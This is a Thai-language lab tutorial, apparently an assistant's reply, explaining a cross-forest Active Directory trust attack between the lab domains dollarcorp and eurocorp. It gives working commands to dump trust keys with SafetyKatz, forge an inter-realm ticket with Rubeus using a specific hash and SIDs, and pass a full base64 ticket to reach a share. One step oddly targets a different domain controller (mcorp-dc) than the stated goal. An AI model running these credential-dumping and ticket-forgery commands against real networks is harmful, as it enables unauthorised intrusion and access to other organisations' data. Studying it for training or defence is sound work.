# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
SafetyKatz.exe -Command '"lsadump::trust /patch"'
```

หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/EUROCORP.LOCAL /rc4:8dcfee918b47ef114e831d49b53b7704 /domain:eurocorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /sids:S-1-5-21-335606122-960912869-3279953914-519 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/eurocorp.local /domain:eurocorp.local /rc4:8dcfee918b47ef114e831d49b53b7704 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```
ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
/sids → SID ของ eurocorp ที่ Trust อนุญาต
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**

```powershell
Rubeus.exe asktgs /service:http/mcorp-dc.MONEYCORP.LOCAL /dc:mcorp-dc.MONEYCORP.LOCAL /ptt /ticket:<FORGED TICKET ที่ได้จากขั้นที่ 2>
```

```powershell
C:\AD\Tools> C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgs /service:cifs/eurocorp-dc.eurocorp.local /dc:eurocorp-dc.eurocorp.local /ptt /ticket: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
```

→ เข้าถึง SharedwithDCorp Share บน eurocorp ได้ครับ!

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?